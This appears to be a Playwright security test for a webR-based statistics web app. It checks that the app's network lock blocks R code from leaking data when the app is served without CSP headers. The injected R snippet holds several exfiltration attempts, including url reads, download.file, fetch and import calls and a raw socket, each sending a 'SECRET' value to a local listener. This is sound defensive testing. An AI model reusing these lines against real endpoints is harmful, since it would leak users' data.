"""Y1 kanıt testi: dist/ HİÇBİR CSP BAŞLIĞI OLMADAN sunulur (düz statik sunucu; yalnızca 'coi' kipinde COOP/COEP).
R, yerel bir dinleyiciye (127.0.0.1:<port>/leak) ağ isteği atmaya çalışır: dinleyici HİÇBİR ŞEY almamalı,
uygulama yine de çalışmalı (analizler), iptal/yeniden başlatma sonrası da kilit sürmeli.

Çalıştırma:  cd app && npm run build && python3 tests/security/leak_nocsp.py
Çıkış kodu 0 = geçti. (Python playwright + chromium gerekir.)
"""
import json, re, sys, threading, time
from functools import partial
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from playwright.sync_api import sync_playwright

import os
DIST = Path(os.environ.get('RDERS_DIST') or Path(__file__).resolve().parents[2] / 'dist')
LEAKS: list[str] = []


class Leak(SimpleHTTPRequestHandler):
    def do_GET(self):
        LEAKS.append(self.path); self.send_response(200); self.send_header('Access-Control-Allow-Origin', '*'); self.send_header('Content-Type', 'text/plain'); self.end_headers(); self.wfile.write(b'x')
    do_POST = do_HEAD = do_OPTIONS = do_GET
    def log_message(self, *a): pass


def make_static(mode):
    class H(SimpleHTTPRequestHandler):
        extensions_map = {**SimpleHTTPRequestHandler.extensions_map, '.wasm': 'application/wasm', '.js': 'text/javascript', '.mjs': 'text/javascript', '.json': 'application/json'}
        def end_headers(self):
            if mode == 'coi':  # yalnızca COOP/COEP/CORP (SharedArrayBuffer kanalı); CSP YOK
                self.send_header('Cross-Origin-Opener-Policy', 'same-origin'); self.send_header('Cross-Origin-Embedder-Policy', 'require-corp'); self.send_header('Cross-Origin-Resource-Policy', 'same-origin')
            super().end_headers()
        def log_message(self, *a): pass
    return partial(H, directory=str(DIST))


def serve(handler, port=0):
    srv = ThreadingHTTPServer(('127.0.0.1', port), handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def snippet(lport):
    u = lambda k: f'http://127.0.0.1:{lport}/leak?{k}=SECRET'
    return '\n'.join([
        f'r1 <- tryCatch(readLines(url("{u("a")}")), error = function(e) "BLOCKED")',
        f'r2 <- tryCatch(download.file("{u("b")}", tempfile(), quiet = TRUE), error = function(e) "BLOCKED")',
        f'r3 <- tryCatch(readLines("{u("c")}"), error = function(e) "BLOCKED")',
        f'r4 <- tryCatch(webr::eval_js("fetch(\'{u("d")}\')"), error = function(e) "BLOCKED")',
        f'r5 <- tryCatch(webr::eval_js("fetch(\'{u("e")}\')", FALSE), error = function(e) "BLOCKED")',
        f'r6 <- tryCatch(webr::eval_js("import(\'{u("f")}\')", FALSE), error = function(e) "BLOCKED")',
        f'r7 <- tryCatch(webr::eval_js("new XMLHttpRequest()", FALSE), error = function(e) "BLOCKED")',
        f'r8 <- tryCatch({{ s <- socketConnection("127.0.0.1", {lport}, blocking = TRUE, open = "r+"); close(s); "OPENED" }}, error = function(e) "BLOCKED", warning = function(w) "BLOCKED")',
        'cat("SONUC:", paste(c(r1[1], r2[1], r3[1], r4[1], r5[1], r6[1], r7[1], r8[1]) == "BLOCKED" | grepl("BLOCKED", c(r1[1], r2[1], r3[1], r4[1], r5[1], r6[1], r7[1], r8[1])), collapse = ","), "\\n")',
    ])


def run_code(p, code, wait_re):
    ed = p.locator('.cm-content'); ed.click(); p.keyboard.press('Control+a'); p.keyboard.press('Delete')
    p.keyboard.insert_text(code)
    p.get_by_role('button', name='Çalıştır').click()
    p.get_by_text(re.compile(wait_re)).first.wait_for(timeout=90000)


def scenario(pw, mode):
    problems = []
    LEAKS.clear()
    leak = serve(Leak); lport = leak.server_address[1]
    static = serve(make_static(mode)); sport = static.server_address[1]
    br = pw.chromium.launch(channel=os.environ.get('RDERS_CHANNEL'))
    ctx = br.new_context(locale='tr-TR'); p = ctx.new_page()
    logs = []
    p.on('console', lambda m: logs.append(m.text))
    p.on('pageerror', lambda e: logs.append('PAGEERR ' + str(e)))
    p.on('dialog', lambda d: d.accept())
    p.goto(f'http://127.0.0.1:{sport}/')
    iso = p.evaluate('crossOriginIsolated')
    if iso != (mode == 'coi'): problems.append(f'{mode}: crossOriginIsolated beklenmedik: {iso}')
    p.get_by_role('button', name=re.compile('Örnek veriyle dene')).click()
    p.wait_for_selector('.panel-data')
    p.get_by_role('status').filter(has_text='R hazır').first.wait_for(timeout=180000)
    # başlıksız barındırmada işçi yanıtında CSP olmadığını doğrula (senaryonun gerçekten başlıksız olduğunu kanıtla)
    csp = p.evaluate(f"fetch('/webr/webr-worker.js', {{method:'HEAD'}}).then(r => r.headers.get('content-security-policy'))")
    if csp: problems.append(f'{mode}: sunucu CSP başlığı göndermemeliydi: {csp}')
    p.get_by_role('button', name=re.compile('Kodu göster')).click(); p.locator('.cm-content').wait_for()
    for round_ in (1, 2):
        run_code(p, snippet(lport), r'SONUC:')
        time.sleep(3)
        out = p.locator('.panel-code, .panel-output, body').first.inner_text()
        m = re.search(r'SONUC: ([A-Za-z,]+)', p.inner_text('body'))
        if not m or 'FALSE' in m.group(1): problems.append(f'{mode}/tur{round_}: bazı R girişimleri engellenmedi: {m.group(1) if m else "çıktı yok"}')
        if LEAKS: problems.append(f'{mode}/tur{round_}: DİNLEYİCİ İSTEK ALDI: {LEAKS}')
        # uygulama hâlâ çalışıyor: kod + menü analizi
        run_code(p, 'print(nrow(veri))', r'\[1\] 100')
        if round_ == 1:
            # İptal / yeniden başlatma: kilit yeni işçide tekrar uygulanmalı
            ed = p.locator('.cm-content'); ed.click(); p.keyboard.press('Control+a'); p.keyboard.press('Delete'); p.keyboard.insert_text('while (TRUE) {}')
            p.get_by_role('button', name='Çalıştır').click(); time.sleep(2)
            p.locator('.panel-code').get_by_role('button', name='İptal').click()
            p.get_by_role('status').filter(has_text='R hazır').first.wait_for(timeout=180000)
            p.locator('.cm-content').click(); p.keyboard.press('Control+a'); p.keyboard.press('Delete')  # temiz çıktı için
    kilit = [l for l in logs if 'ağ kilidi aktif' in l]
    if len(kilit) < 2: problems.append(f'{mode}: ağ kilidi günlüğü {len(kilit)} kez (iptal sonrası da bekleniyordu): {kilit}')
    # menü analizi (kilitten sonra da çalışmalı)
    kat = json.loads((Path(__file__).resolve().parents[3] / 'shared' / 'katalog.json').read_text(encoding='utf-8'))
    title = kat['analyses']['descriptives']['title']
    label = next(m['label'] for m in kat['menus'] if 'descriptives' in m['items'])
    p.get_by_role('menuitem', name='Analiz', exact=True).first.click()
    it = p.get_by_role('menuitem', name=label, exact=True).first; it.hover(); it.click()
    p.get_by_role('menuitem', name=title + '…', exact=True).first.click()
    dlg = p.get_by_role('dialog'); dlg.wait_for()
    slot = kat['analyses']['descriptives']['slots'][0]['label']
    dlg.locator('[data-var="final_notu"]').first.click()
    dlg.get_by_role('button', name=re.compile(f'"{re.escape(slot)}" kutusuna taşı')).click()
    n0 = p.locator('section.output-item').count()
    dlg.get_by_role('button', name='Tamam', exact=True).click()
    p.wait_for_function('n => document.querySelectorAll("section.output-item").length > n', arg=n0, timeout=120000)
    errs = [l for l in logs if l.startswith('PAGEERR')]
    if errs: problems.append(f'{mode}: sayfa hataları: {errs[:3]}')
    br.close(); leak.shutdown(); static.shutdown()
    return problems


if __name__ == '__main__':
    if not (DIST / 'index.html').exists(): sys.exit('önce `npm run build`')
    allp = []
    with sync_playwright() as pw:
        for mode in ('none', 'coi'):
            t = time.time(); pr = scenario(pw, mode)
            print(f'[{mode}] {"GEÇTİ" if not pr else "KALDI"} ({time.time()-t:.0f} sn)')
            for x in pr: print('   -', x)
            allp += pr
    sys.exit(1 if allp else 0)
